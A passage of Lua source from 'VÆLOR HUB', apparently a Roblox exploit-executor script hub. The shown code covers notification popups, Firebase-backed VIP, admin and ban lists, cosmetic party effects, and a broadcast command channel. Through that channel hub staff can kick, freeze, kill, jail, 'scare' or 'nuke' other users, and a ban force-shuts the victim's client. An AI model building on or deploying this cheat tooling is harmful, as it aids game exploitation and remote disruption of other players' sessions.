			local store = ragStore
			ragStore = nil
			if store then
				for _, e in ipairs(store) do
					pcall(function()
						if e[1].Parent then
							e[1].Enabled = true
						end
						e[2]:Destroy()
						e[3]:Destroy()
						e[4]:Destroy()
			end)
				end
			end
			if hum then
				hum.PlatformStand = false
				hum:ChangeState(Enum.HumanoidStateType.GettingUp)
			end
		end
	end
	local giveawayJoined = {}
	local joinedCount = 0
	local acceptedCount, declinedCount = 0, 0
	local acceptedStat, declinedStat, joinStat
	local activeCall = false

	local function clean(text)
		text = tostring(text or "")
		text = text:gsub("[%c]", " ")
		text = text:gsub("^%s+", ""):gsub("%s+$", "")
		return string.sub(text, 1, CMD_MAX_TEXT)
	end

	local function isStaffName(username)
		local rank = Library.GetCardTitle(username)
		return rank == "OWNER" or rank == "ADMIN", rank
	end

	-- Firebase helper -----------------------------------------------------------------------------
	local function fb(method, path, bodyTable)
		if not httpRequest then
			return false, nil
		end
		local ok, res = pcall(httpRequest, {
			Url = fbBase .. path,
			Method = method,
			Headers = { ["Content-Type"] = "application/json" },
			Body = type(bodyTable) == "string" and bodyTable or (bodyTable and InfoHttp:JSONEncode(bodyTable) or nil),
		})
		if not ok or type(res) ~= "table" then
			return false, nil
		end
		local code = tonumber(res.StatusCode) or 0
		return (res.Success == true) or (code >= 200 and code < 300), res
	end

	-- Popup holder (top center, above everything) ------------------------------------------------
	local holder = create("Frame", {
		Name = "AdminPopups",
		AnchorPoint = Vector2.new(0.5, 0),
		Position = UDim2.new(0.5, 0, 0, 12),
		Size = UDim2.new(0.92, 0, 1, -24),
		BackgroundTransparency = 1,
		ZIndex = 50,
		Parent = Loader.Gui,
	})
	create("UISizeConstraint", { MaxSize = Vector2.new(400, 99999), Parent = holder })
	create("UIListLayout", {
		SortOrder = Enum.SortOrder.LayoutOrder,
		Padding = UDim.new(0, 8),
		HorizontalAlignment = Enum.HorizontalAlignment.Center,
		Parent = holder,
	})

	local function cardCount()
		local n = 0
		for _, child in ipairs(holder:GetChildren()) do
			if child:IsA("Frame") then
				n += 1
			end
		end
		return n
	end

	local function addLabel(parent, order, text, size, color, font)
		return create("TextLabel", {
			LayoutOrder = order,
			Size = UDim2.new(1, 0, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundTransparency = 1,
			Text = text,
			TextColor3 = color,
			Font = font or Enum.Font.Gotham,
			TextSize = size,
			TextWrapped = true,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextYAlignment = Enum.TextYAlignment.Top,
			ZIndex = 51,
			Parent = parent,
		})
	end

	-- Banner card: icon circle + title + line + text + progress bar -------------------------------
	local function buildCard(accent, titleText, icon, duration)
		local alive = true
		local card = create("Frame", {
			Size = UDim2.new(1, 0, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundColor3 = theme.Background,
			BorderSizePixel = 0,
			Active = true,
			ZIndex = 51,
			Parent = holder,
		})
		addCorner(card, 12)
		addStroke(card, accent, 2, 0)
		local scale = create("UIScale", { Scale = 0.85, Parent = card })
		Loader:Tween(scale, TI.Back, { Scale = 1 })

		local iconFrame = create("Frame", {
			Position = UDim2.fromOffset(12, 14),
			Size = UDim2.fromOffset(46, 46),
			BackgroundColor3 = accent:Lerp(Color3.new(0, 0, 0), 0.6),
			BorderSizePixel = 0,
			ZIndex = 51,
			Parent = card,
		})
		addCorner(iconFrame, UDim.new(1, 0))
		addStroke(iconFrame, accent, 2, 0)
		create("TextLabel", {
			Size = UDim2.fromScale(1, 1),
			BackgroundTransparency = 1,
			Text = icon,
			TextSize = 22,
			Font = Enum.Font.GothamBold,
			TextColor3 = theme.Text,
			ZIndex = 52,
			Parent = iconFrame,
		})

		local body = create("Frame", {
			Size = UDim2.new(1, 0, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundTransparency = 1,
			ZIndex = 51,
			Parent = card,
		})
		addPadding(body, 12, 12, 12, 70)
		create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 6), Parent = body })

		addLabel(body, 1, titleText, 14, accent:Lerp(Color3.new(1, 1, 1), 0.35), Enum.Font.GothamBold)
		create("Frame", {
			LayoutOrder = 2,
			Size = UDim2.new(1, 0, 0, 2),
			BackgroundColor3 = accent,
			BorderSizePixel = 0,
			ZIndex = 51,
			Parent = body,
		})

		local track = create("Frame", {
			LayoutOrder = 100,
			Size = UDim2.new(1, 0, 0, 4),
			BackgroundColor3 = theme.SurfaceLight,
			BorderSizePixel = 0,
			ZIndex = 51,
			Parent = body,
		})
		addCorner(track, UDim.new(1, 0))
		local fill = create("Frame", {
			Size = UDim2.fromScale(1, 1),
			BackgroundColor3 = accent,
			BorderSizePixel = 0,
			ZIndex = 52,
			Parent = track,
		})
		addCorner(fill, UDim.new(1, 0))
		Loader:Tween(fill, TweenInfo.new(duration, Enum.EasingStyle.Linear), { Size = UDim2.fromScale(0, 1) })

		local function dismiss()
			if not alive then
				return
			end
			alive = false
			Loader:Tween(scale, TI.Fast, { Scale = 0 })
			task.delay(0.2, function()
				card:Destroy()
			end)
		end
		task.delay(duration, dismiss)

		return card, body, dismiss
	end

	-- IY-style card: dark box, centered title + text, two buttons at the bottom -------------------
	-- onLeft / onRight receive (dismiss). Returns card, dismiss, leftButton.
	local function buildIYCard(titleText, bodyText, leftText, rightText, duration, onLeft, onRight)
		local alive = true
		local card = create("Frame", {
			Size = UDim2.new(1, 0, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundColor3 = Color3.fromRGB(35, 35, 35),
			BackgroundTransparency = 0.1,
			BorderSizePixel = 0,
			Active = true,
			ZIndex = 51,
			Parent = holder,
		})
		create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Parent = card })

		local top = create("Frame", {
			LayoutOrder = 1,
			Size = UDim2.new(1, 0, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundTransparency = 1,
			ZIndex = 51,
			Parent = card,
		})
		addPadding(top, 10, 10, 8, 10)
		create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 4), Parent = top })

		local function centered(order, text, size, font)
			local l = addLabel(top, order, text, size, theme.Text, font)
			l.TextXAlignment = Enum.TextXAlignment.Center
			return l
		end
		centered(1, titleText, 16, Enum.Font.GothamBold)
		centered(2, bodyText, 13, Enum.Font.Gotham)

		local row = create("Frame", {
			LayoutOrder = 2,
			Size = UDim2.new(1, 0, 0, 34),
			BackgroundTransparency = 1,
			ZIndex = 51,
			Parent = card,
		})
		local function dismiss()
			if not alive then
				return
			end
			alive = false
			card:Destroy()
		end
		local function btn(text, pos, cb)
			local b = create("TextButton", {
				Position = pos,
				Size = UDim2.new(0.5, -1, 1, 0),
				BackgroundColor3 = Color3.fromRGB(55, 55, 55),
				BackgroundTransparency = 0.1,
				AutoButtonColor = true,
				Text = text,
				TextColor3 = theme.Text,
				Font = Enum.Font.GothamBold,
				TextSize = 14,
				BorderSizePixel = 0,
				ZIndex = 52,
				Parent = row,
			})
			b.Activated:Connect(function()
				if alive then
					cb(dismiss)
				end
			end)
			return b
		end
		local leftBtn = btn(leftText, UDim2.new(0, 0, 0, 0), onLeft)
		btn(rightText, UDim2.new(0.5, 1, 0, 0), onRight)

		task.delay(duration, dismiss)
		return card, dismiss, leftBtn
	end

	-- Invite card: "<RANK> INVITING TO THEIR SERVER" + Decline on the side + TELEPORT below -------
	local function buildInviteCard(rank, accent, display, username, note, duration, onTeleport, onDecline)
		local alive = true
		local card = create("Frame", {
			Size = UDim2.new(1, 0, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundColor3 = theme.Background,
			BorderSizePixel = 0,
			Active = true,
			ZIndex = 51,
			Parent = holder,
		})
		addCorner(card, 12)
		addStroke(card, accent, 2, 0)
		local scale = create("UIScale", { Scale = 0.85, Parent = card })
		Loader:Tween(scale, TI.Back, { Scale = 1 })
		create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Parent = card })

		-- top: text on the left, DECLINE on the right side
		local top = create("Frame", {
			LayoutOrder = 1,
			Size = UDim2.new(1, 0, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundTransparency = 1,
			ZIndex = 51,
			Parent = card,
		})
		addPadding(top, 12, 10, 8, 12)

		local textCol = create("Frame", {
			Size = UDim2.new(1, -84, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundTransparency = 1,
			ZIndex = 51,
			Parent = top,
		})
		create("UIListLayout", { SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 4), Parent = textCol })
		addLabel(textCol, 1, rank .. " INVITING TO THEIR SERVER", 14, accent:Lerp(Color3.new(1, 1, 1), 0.35), Enum.Font.GothamBold)
		addLabel(textCol, 2, display .. " (@" .. string.sub(tostring(username), 1, 30) .. ")", 12, theme.SubText)
		if note and note ~= "" then
			addLabel(textCol, 3, '"' .. note .. '"', 12, theme.Text)
		end

		local function dismiss()
			if not alive then
				return
			end
			alive = false
			Loader:Tween(scale, TI.Fast, { Scale = 0 })
			task.delay(0.2, function()
				card:Destroy()
			end)
		end

		local declineBtn = create("TextButton", {
			AnchorPoint = Vector2.new(1, 0),
			Position = UDim2.new(1, 0, 0, 0),
			Size = UDim2.fromOffset(74, 30),
			BackgroundColor3 = theme.SurfaceLight,
			AutoButtonColor = false,
			Text = "Decline",
			TextColor3 = theme.Text,
			Font = Enum.Font.GothamBold,
			TextSize = 13,
			BorderSizePixel = 0,
			ZIndex = 52,
			Parent = top,
		})
		addCorner(declineBtn, 8)
		addStroke(declineBtn, theme.Error, 1, 0.3)
		Loader:_AddButtonFx(declineBtn, theme.SurfaceLight, theme.Error:Lerp(theme.Background, 0.4))
		declineBtn.Activated:Connect(function()
			if alive then
				onDecline(dismiss)
			end
		end)

		-- bottom: TELEPORT
		local bottom = create("Frame", {
			LayoutOrder = 2,
			Size = UDim2.new(1, 0, 0, 0),
			AutomaticSize = Enum.AutomaticSize.Y,
			BackgroundTransparency = 1,
			ZIndex = 51,
			Parent = card,
		})
		addPadding(bottom, 0, 12, 10, 12)
		local tpBtn = create("TextButton", {
			Size = UDim2.new(1, 0, 0, 36),
			BackgroundColor3 = theme.Success:Lerp(theme.Background, 0.25),
			AutoButtonColor = false,
			Text = "TELEPORT",
			TextColor3 = theme.Text,
			Font = Enum.Font.GothamBold,
			TextSize = 14,
			BorderSizePixel = 0,
			ZIndex = 52,
			Parent = bottom,
		})
		addCorner(tpBtn, 8)
		Loader:_AddButtonFx(tpBtn, theme.Success:Lerp(theme.Background, 0.25), theme.Success)
		tpBtn.Activated:Connect(function()
			if alive then
				onTeleport(dismiss)
			end
		end)

		-- timer bar
		local track = create("Frame", {
			LayoutOrder = 3,
			Size = UDim2.new(1, 0, 0, 4),
			BackgroundColor3 = theme.SurfaceLight,
			BorderSizePixel = 0,
			ZIndex = 51,
			Parent = card,
		})
		local fill = create("Frame", {
			Size = UDim2.fromScale(1, 1),
			BackgroundColor3 = accent,
			BorderSizePixel = 0,
			ZIndex = 52,
			Parent = track,
		})
		Loader:Tween(fill, TweenInfo.new(duration, Enum.EasingStyle.Linear), { Size = UDim2.fromScale(0, 1) })
		task.delay(duration, dismiss)

		return card, dismiss
	end

	-- VIP list (Firebase) ------------------------------------------------------------------------
	local firstVip = true

	local function refreshVip()
		local ok, res = fb("GET", "/vip.json")
		if not ok or type(res.Body) ~= "string" then
			return
		end
		local okJson, data = pcall(InfoHttp.JSONDecode, InfoHttp, res.Body)
		if not okJson then
			return
		end
		local newSet = {}
		local newTitles = { VERIFIED = {}, PREMIUM = {} }
		if type(data) == "table" then
			for key, entry in pairs(data) do
				local exp = type(entry) == "table" and tonumber(entry.exp)
				if not exp or exp > os.time() then -- no "exp" = permanent
					local lk = string.lower(tostring(key))
					local tl = type(entry) == "table" and entry.title
					if tl == "VERIFIED" or tl == "PREMIUM" then
						newTitles[tl][lk] = true
					else
						newSet[lk] = true
					end
				end
			end
		end
		local function sameKeys(a, b)
			for k in pairs(a) do
				if not b[k] then return false end
			end
			for k in pairs(b) do
				if not a[k] then return false end
			end
			return true
		end
		local function myTitleOf(t)
			return (t.PREMIUM[myLower] and "PREMIUM") or (t.VERIFIED[myLower] and "VERIFIED") or nil
		end
		local hadTitle = myTitleOf(Library.TitleSets)
		local changed = not (sameKeys(Library.VipSet, newSet)
			and sameKeys(Library.TitleSets.VERIFIED, newTitles.VERIFIED)
			and sameKeys(Library.TitleSets.PREMIUM, newTitles.PREMIUM))
		Library.TitleSets = newTitles
		local nowTitle = myTitleOf(newTitles)
		if nowTitle and nowTitle ~= hadTitle and not firstVip and not isStaff then
			Loader:Notify({ Title = nowTitle, Content = "You received the " .. nowTitle .. " title!", Type = "Success", Duration = 6, Force = true })
		end
		if changed and Library.RefreshTags then
			pcall(Library.RefreshTags)
		end
		local was = Library.VipSet[myLower]
		Library.VipSet = newSet
		if newSet[myLower] and not was and not firstVip and not isStaff then
			Loader:Notify({ Title = "VIP", Content = "You received the VIP title!", Type = "Success", Duration = 6, Force = true })
		end
		firstVip = false
		if Library.EnforceVipTheme then
			pcall(Library.EnforceVipTheme)
		end
	end

	-- ADMIN list refresh (Firebase /admins): gives / takes the ADMIN rank live (no trust in the chat payload) ---
	Library.Adm.Refresh = function()
		local set, info = Library.FetchAdmins()
		if not set then
			return
		end
		local was = Library.AdminSet[myLower] and true or false
		Library.AdminSet, Library.AdminInfo = set, info
		local now = set[myLower] and true or false
		if myRank ~= "OWNER" then
			if now and not was then
				Loader:Notify({ Title = "ADMIN", Content = "You received the ADMIN rank! Re-execute VÆLOR HUB to open your Admin Panel.", Type = "Success", Duration = 10, Force = true })
			elseif was and not now then
				Loader:Notify({ Title = "ADMIN", Content = "Your ADMIN rank has ended.", Type = "Warning", Duration = 8, Force = true })
				if Library.Adm.Window then
					pcall(function()
						Library.Adm.Window:Destroy()
					end)
					Library.Adm.Window = nil
				end
			end
		end
		if Library.RefreshTags then
			pcall(Library.RefreshTags)
		end
	end

	local firstMod = true
	local banHandled = false

	local function fetchSet(path)
		local ok, res = fb("GET", path)
		if not ok or type(res.Body) ~= "string" then
			return nil
		end
		local okJson, data = pcall(InfoHttp.JSONDecode, InfoHttp, res.Body)
		if not okJson then
			return nil
		end
		local set = {}
		if type(data) == "table" then
			for key in pairs(data) do
				set[string.lower(tostring(key))] = true
			end
		end
		return set
	end

	local function applyBan()
		if banHandled or (PROTECT_OWNER_BAN and myRank == "OWNER") then
			return
		end
		banHandled = true
		Loader:Notify({ Title = "VÆLOR HUB", Content = "YOUR ACCESS TO VÆLOR HUB HAS BEEN TERMINATED", Type = "Error", Duration = 99999999, Force = true })
		task.delay(2.5, function()
			if not Loader._destroyed then
				Loader:Destroy()
			end
			pcall(function()
				LocalPlayer:Kick("YOUR ACCESS TO VÆLOR HUB HAS BEEN TERMINATED")
			end)
			-- Kick() does not always close a mobile/exploit client immediately: force it too
			task.delay(0.5, function()
				pcall(function() game:Shutdown() end)
			end)
		end)
	end

	local function refreshModeration()
		local muted = fetchSet("/muted.json")
		if muted then
			local was = Library.MutedSet[myLower]
			Library.MutedSet = muted
			if muted[myLower] and not was and not firstMod then
				Loader:Notify({ Title = "Muted", Content = "An admin muted you in Global Chat.", Type = "Warning", Duration = 6, Force = true })
			end
		end
		local tagoff = Library.TagPersist ~= false and fetchSet("/tagoff.json")
		if tagoff then
			Library.TagHidden.OWNER = tagoff.owner or nil
			Library.TagHidden.ADMIN = tagoff.admin or nil
			if Library.RefreshTags then
				Library.RefreshTags()
			end
		end
		local banned = fetchSet("/banned.json")
		if banned then
			Library.BannedSet = banned
			if banned[myLower] then
				applyBan()
			end
		end
		firstMod = false
	end

	local function saveVip(lname, by, days, title)
		-- title = nil -> VIP; "VERIFIED" / "PREMIUM" -> that title (one title per user, stored in /vip)
		local ok = fb("PUT", "/vip/" .. lname .. ".json", {
			by = by,
			t = os.time(),
			exp = days and (os.time() + days * 86400) or nil, -- nil = permanent
			title = title,
		})
		if ok then
			Library.VipSet[lname] = nil
			Library.TitleSets.VERIFIED[lname] = nil
			Library.TitleSets.PREMIUM[lname] = nil
			if title then
				Library.TitleSets[title][lname] = true
			else
				Library.VipSet[lname] = true
			end
		end
		return ok
	end

	-- Post a command / response ------------------------------------------------------------------
	-- Fun effect: emoji rain over the screen of every hub user (cosmetic only) --------------------
	local PARTY_STYLES = {
		Confetti = { "🎉", "🎊", "✨", "🥳" },
		Hearts = { "💜", "💖", "💗", "💞" },
		Snow = { "❄️", "⛄", "❄️", "✨" },
		Stars = { "⭐", "🌟", "✨", "💫" },
		Fire = { "🔥", "✨", "🔥", "💥" },
	}
	Library.PartyStyles = PARTY_STYLES
	Library.ShowParty = function(style, fromName)
		local emojis = PARTY_STYLES[style]
		if not emojis then
			return
		end
		local tweens = game:GetService("TweenService")
		local layer = Instance.new("Frame")
		layer.Name = "PartyLayer"
		layer.BackgroundTransparency = 1
		layer.Size = UDim2.fromScale(1, 1)
		layer.ZIndex = 60
		layer.Active = false
		layer.ClipsDescendants = true
		layer.Parent = Loader.Gui
		for i = 1, 45 do
			task.delay(math.random() * 3, function()
				if not layer.Parent then
					return
				end
				local size = math.random(18, 34)
				local x = math.random()
				local floatUp = style == "Hearts" or style == "Fire"
				local sway = math.random(-12, 12) / 100
				local piece = Instance.new("TextLabel")
				piece.BackgroundTransparency = 1
				piece.Text = emojis[math.random(1, #emojis)]
				piece.TextSize = size
				piece.Size = UDim2.fromOffset(size + 6, size + 6)
				piece.Position = UDim2.new(x, 0, floatUp and 1 or 0, floatUp and 20 or -50)
				piece.Rotation = math.random(-30, 30)
				piece.ZIndex = 60
				piece.Parent = layer
				local fall = math.random(35, 60) / 10
				local goal = {
					Position = UDim2.new(math.clamp(x + sway, 0, 1), 0, floatUp and 0 or 1, floatUp and -50 or 20),
					Rotation = math.random(-200, 200),
				}
				tweens:Create(piece, TweenInfo.new(fall, Enum.EasingStyle.Sine), goal):Play()
				task.delay(fall + 0.1, function()
					piece:Destroy()
				end)
			end)
		end
		task.delay(9, function()
			layer:Destroy()
		end)
		if fromName then
			Loader:Notify({ Title = "Party Time!", Content = fromName .. " started a " .. style .. " party", Type = "Success", Duration = 4 })
		end
	end

	-- MORE FUN EFFECTS (cosmetic only, client side). Everything lives on Library to save locals ----
	Library.PartyStyles.Disco = { "🪩", "🎵", "🎶", "💃", "🕺" }
	Library.FxKinds = { fireworks = true, disco = true, countdown = true, bigtext = true, coin = true, dice = true, emoji = true, mega = true }
	Library.FxCount = 0

	Library.CutText = function(text, n)
		text = tostring(text or "")
		local ok, off = pcall(utf8.offset, text, n + 1)
		if not ok then
			return string.sub(text, 1, n)
		end
		if off then
			return string.sub(text, 1, off - 1)
		end
		return text
	end

	Library.FxLayer = function(life)
		local layer = Instance.new("Frame")
		layer.Name = "FxLayer"
		layer.BackgroundTransparency = 1
		layer.Size = UDim2.fromScale(1, 1)
		layer.ZIndex = 61
		layer.Active = false
		layer.ClipsDescendants = true
		layer.Parent = Loader.Gui
		Library.FxCount += 1
		task.delay(life, function()
			Library.FxCount = math.max(0, Library.FxCount - 1)
			layer:Destroy()
		end)
		return layer
	end

	Library.RunFx = function(kind, data, fromName)
		if not Library.FxKinds[kind] or Library.FxCount >= 2 then
			return
		end
		data = type(data) == "table" and data or {}
		local tweens = game:GetService("TweenService")
		local gold = Color3.fromRGB(255, 220, 90)

		local function label(parent, text, size, color)
			local l = Instance.new("TextLabel")
			l.BackgroundTransparency = 1
			l.Text = text
			l.TextSize = size
			l.TextColor3 = color or Color3.new(1, 1, 1)
			l.Font = Enum.Font.GothamBlack
			l.TextWrapped = true
			l.AnchorPoint = Vector2.new(0.5, 0.5)
			l.Position = UDim2.fromScale(0.5, 0.45)
			l.Size = UDim2.new(0.9, 0, 0, size * 2 + 20)
			l.ZIndex = 62
			l.Parent = parent
			local stroke = Instance.new("UIStroke")
			stroke.Thickness = 2
			stroke.Color = Color3.fromRGB(20, 20, 30)
			stroke.Parent = l
			return l
		end

		local function fade(l, t)
			tweens:Create(l, TweenInfo.new(t), { TextTransparency = 1 }):Play()
			local stroke = l:FindFirstChildOfClass("UIStroke")
			if stroke then
				tweens:Create(stroke, TweenInfo.new(t), { Transparency = 1 }):Play()
			end
		end

		local function pop(l, from, to)
			l.TextSize = from
			tweens:Create(l, TweenInfo.new(0.35, Enum.EasingStyle.Back, Enum.EasingDirection.Out), { TextSize = to }):Play()
		end

		local function fireworks()
			local layer = Library.FxLayer(7)
			for b = 1, 6 do
				task.delay((b - 1) * 0.7, function()
					if not layer.Parent then
						return
					end
					local cx, cy = 0.15 + math.random() * 0.7, 0.15 + math.random() * 0.4
					local hue = math.random()
					for i = 1, 16 do
						local ang = (i / 16) * math.pi * 2
						local dist = math.random(70, 130)
						local piece = Instance.new("TextLabel")
						piece.BackgroundTransparency = 1
						piece.Text = "●"
						piece.TextSize = math.random(12, 20)
						piece.TextColor3 = Color3.fromHSV((hue + i / 64) % 1, 0.7, 1)
						piece.AnchorPoint = Vector2.new(0.5, 0.5)
						piece.Size = UDim2.fromOffset(20, 20)
						piece.Position = UDim2.fromScale(cx, cy)
						piece.ZIndex = 62
						piece.Parent = layer
						tweens:Create(piece, TweenInfo.new(1.1, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), {
							Position = UDim2.new(cx, math.cos(ang) * dist, cy, math.sin(ang) * dist + 25),
							TextTransparency = 1,
						}):Play()
						task.delay(1.2, function()
							piece:Destroy()
						end)
					end
				end)
			end
		end

		if kind == "fireworks" then
			fireworks()

		elseif kind == "mega" then
			fireworks()
			Library.ShowParty("Confetti", nil)

		elseif kind == "disco" then
			-- slow, soft colour wash (no strobing / fast flashing)
			local layer = Library.FxLayer(9)
			local wash = Instance.new("Frame")
			wash.BorderSizePixel = 0
			wash.Size = UDim2.fromScale(1, 1)
			wash.BackgroundTransparency = 0.86
			wash.BackgroundColor3 = Color3.fromHSV(math.random(), 0.8, 1)
			wash.ZIndex = 61
			wash.Parent = layer
			task.spawn(function()
				local hue = math.random()
				for _ = 1, 6 do
					if not wash.Parent then
						return
					end
					hue = (hue + 0.17) % 1
					tweens:Create(wash, TweenInfo.new(1.4, Enum.EasingStyle.Sine), { BackgroundColor3 = Color3.fromHSV(hue, 0.8, 1) }):Play()
					task.wait(1.4)
				end
				if wash.Parent then
					tweens:Create(wash, TweenInfo.new(0.8), { BackgroundTransparency = 1 }):Play()
				end
			end)
			Library.ShowParty("Disco", nil)

		elseif kind == "countdown" then
			local secs = math.clamp(math.floor(tonumber(data.secs) or 3), 3, 10)
			local goText = tostring(data.text or "")
			if goText == "" then
				goText = "GO!"
			end
			local layer = Library.FxLayer(secs + 4)
			task.spawn(function()
				for n = secs, 1, -1 do
					if not layer.Parent then
						return
					end
					local l = label(layer, tostring(n), 110, gold)
					pop(l, 40, 110)
					task.wait(0.7)
					fade(l, 0.3)
					task.wait(0.3)
					l:Destroy()
				end
				if not layer.Parent then
					return
				end
				local go = label(layer, goText, 70, Color3.fromRGB(120, 255, 140))
				pop(go, 30, 70)
				Library.ShowParty("Confetti", nil)
				task.wait(1.6)
				fade(go, 0.4)
			end)

		elseif kind == "bigtext" then
			local text = tostring(data.text or "")
			if text == "" then
				return
			end
			local dur = math.clamp(tonumber(data.dur) or 6, 3, 15)
			local layer = Library.FxLayer(dur + 1)
			local l = label(layer, text, 44, Color3.new(1, 1, 1))
			pop(l, 10, 44)
			task.spawn(function()
				local t0 = os.clock()
				while l.Parent and os.clock() - t0 < dur do
					l.TextColor3 = Color3.fromHSV(((os.clock() - t0) * 0.25) % 1, 0.55, 1)
					task.wait(0.05)
				end
				if l.Parent then
					fade(l, 0.5)
				end
			end)

		elseif kind == "coin" then
			local result = data.val == "Tails" and "Tails" or "Heads"
			local layer = Library.FxLayer(5)
			local coin = label(layer, "🪙", 80)
			coin.Position = UDim2.fromScale(0.5, 0.38)
			local res = label(layer, "", 40, gold)
			res.Position = UDim2.fromScale(0.5, 0.58)
			tweens:Create(coin, TweenInfo.new(1.8, Enum.EasingStyle.Quad, Enum.EasingDirection.Out), { Rotation = 1080 }):Play()
			task.delay(1.9, function()
				if res.Parent then
					res.Text = string.upper(result) .. "!"
					pop(res, 18, 40)
				end
			end)

		elseif kind == "dice" then
			local sides = (tonumber(data.sides) == 20 or tonumber(data.sides) == 100) and tonumber(data.sides) or 6
			local val = math.clamp(math.floor(tonumber(data.val) or 1), 1, sides)
			local layer = Library.FxLayer(5)
			local icon = label(layer, "🎲", 70)
			icon.Position = UDim2.fromScale(0.5, 0.36)
			local num = label(layer, "?", 60, gold)
			num.Position = UDim2.fromScale(0.5, 0.56)
			task.spawn(function()
				for i = 1, 14 do
					if not num.Parent then
						return
					end
					num.Text = tostring(math.random(1, sides))
					icon.Rotation = (i * 40) % 360
					task.wait(0.1 + i * 0.012)
				end
				if num.Parent then
					num.Text = tostring(val) .. " / " .. tostring(sides)
					icon.Rotation = 0
					pop(num, 30, 60)
				end
			end)

		elseif kind == "emoji" then
			local e = Library.CutText(data.text, 3)
			if e == "" then
				return
			end
			Library.PartyStyles.Custom = { e, e, e, "✨" }
			Library.ShowParty("Custom", nil)
		end

		if fromName then
			local names = { fireworks = "Fireworks", disco = "Disco Mode", countdown = "a Countdown", bigtext = "a Big Text", coin = "a Coin Flip", dice = "a Dice Roll", emoji = "an Emoji Rain", mega = "a MEGA Party" }
			Loader:Notify({ Title = "Fun", Content = fromName .. " started " .. (names[kind] or kind), Type = "Success", Duration = 3 })
		end
	end

	-- SERVER announcement in Global Chat for moderation / admin commands ---------------------------
	-- Text is built from a fixed template on every client (only the validated username + the staff
	-- rank come from the command), so nobody can fake a message through it.
	local function cmdAnnounceText(data, rank)
		local c = data.c
		local by = (rank == "OWNER" or rank == "ADMIN") and (Library.GetStaffLabel(data.name) or rank) or nil
		if not by then
			return nil
		end
		local removeAll = c == "vip" and data.act == "removeall"
		if c == "xfx" and data.kind == "nuke" and tostring(data.target) == "global" then
			return "NUKE HAS BEEN LAUNCHED BY " .. by .. " ON ALL SERVERS"
		end
		local target = string.upper(tostring(data.target or ""))
		if not removeAll and (target == "" or target == "ALL" or not target:match("^[%w_]+$")) then
			return nil
		end
		local off = data.act == "remove"
		if c == "xfx" then
			if data.kind == "scare" then
				return target .. " HAS BEEN SCARED BY " .. by
			end
			return nil
		elseif c == "ban" then
			return target .. (off and " HAS BEEN UNBANNED BY " or " HAS BEEN BANNED BY ") .. by
		elseif c == "mute" then
			return target .. (off and " HAS BEEN UNMUTED BY " or " HAS BEEN MUTED BY ") .. by
		elseif c == "admin" then
			if off then
				return target .. "'S ADMIN HAS BEEN REMOVED BY " .. by
			end
			return target .. " HAS BEEN GIVEN ADMIN BY " .. by
		elseif c == "vip" then
			if removeAll then
				return "ALL VIPS HAVE BEEN REMOVED BY " .. by
			end
			if off then
				return target .. "'S TITLE HAS BEEN REMOVED BY " .. by
			end
			local tl = (data.title == "VERIFIED" or data.title == "PREMIUM") and data.title or "VIP"
			return target .. " HAS BEEN GIVEN " .. tl .. " BY " .. by
		end
		local phrases = {
			kick = " HAS BEEN KICKED BY ",
			warn = " HAS BEEN WARNED BY ",
			freeze = " HAS BEEN FROZEN BY ",
			unfreeze = " HAS BEEN UNFROZEN BY ",
			kill = " HAS BEEN KILLED BY ",
			respawn = " HAS BEEN RESPAWNED BY ",
			rejoin = " HAS BEEN SENT TO REJOIN BY ",
			jail = " HAS BEEN JAILED BY ",
			unjail = " HAS BEEN UNJAILED BY ",
			ragdoll = " HAS BEEN RAGDOLLED BY ",
			unragdoll = " HAS BEEN UN-RAGDOLLED BY ",
			sit = " HAS BEEN MADE TO SIT BY ",
			bring = " HAS BEEN BROUGHT BY ",
			backrooms = " HAS BEEN SENT TO THE BACKROOMS BY ",
			unbackrooms = " HAS BEEN BROUGHT BACK FROM THE BACKROOMS BY ",
		}
		if phrases[c] then
			return target .. phrases[c] .. by
		end
		return nil
	end

	local function announceCmd(data, rank)
		if not Library.ChatLog then
			return
		end
		local okT, text = pcall(cmdAnnounceText, data, rank)
		if okT and text then
			pcall(Library.ChatLog.AddSystem, Library.ChatLog, text)
		end
	end

	local function post(payload)
		if not httpRequest then
			error("Your executor has no HTTP support.")
		end
		if myRank == "ADMIN" and not Library.Adm.Allowed[payload.c] then
			error("Your ADMIN rank cannot use this feature.")
		end
		if myRank == "ADMIN" and payload.c == "xfx" then
			local t = string.lower(tostring(payload.target or ""))
			if t == "" or t == "all" or (t == "global" and payload.kind ~= "nuke") then
				error("ADMIN effects work on one player only.") -- (only the global NUKE is allowed for ADMIN)
			end
		end
		payload.k = CMD_KEY
		payload.uid = LocalPlayer.UserId
		payload.name = LocalPlayer.Name
		payload.display = LocalPlayer.DisplayName
		payload.n = payload.n or (LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time())
		seen[payload.n] = true
		announceCmd(payload, myRank) -- the staff member who ran it sees the SERVER line too
		local ok, res, code
		for attempt = 1, 5 do
			ok, res = pcall(httpRequest, {
				Url = CMD_URL,
				Method = "POST",
				Headers = { ["Content-Type"] = "text/plain" },
				Body = InfoHttp:JSONEncode(payload),
			})
			code = ok and type(res) == "table" and tonumber(res.StatusCode) or 0
			if ok and code >= 200 and code < 300 then break end
			if code == 429 then
				getgenv().__VAELOR_NTFY.pauseUntil = os.clock() + 25
			end
			if attempt < 5 then task.wait(attempt * 2.5) end
		end
		if not ok or not ((type(res) == "table" and res.Success == true) or (code >= 200 and code < 300)) then
			warn("[VAELOR] Broadcast failed (" .. tostring(payload.c) .. "/" .. tostring(payload.kind) .. "): " .. tostring(not ok and res or ("HTTP " .. tostring(code))))
			pcall(function()
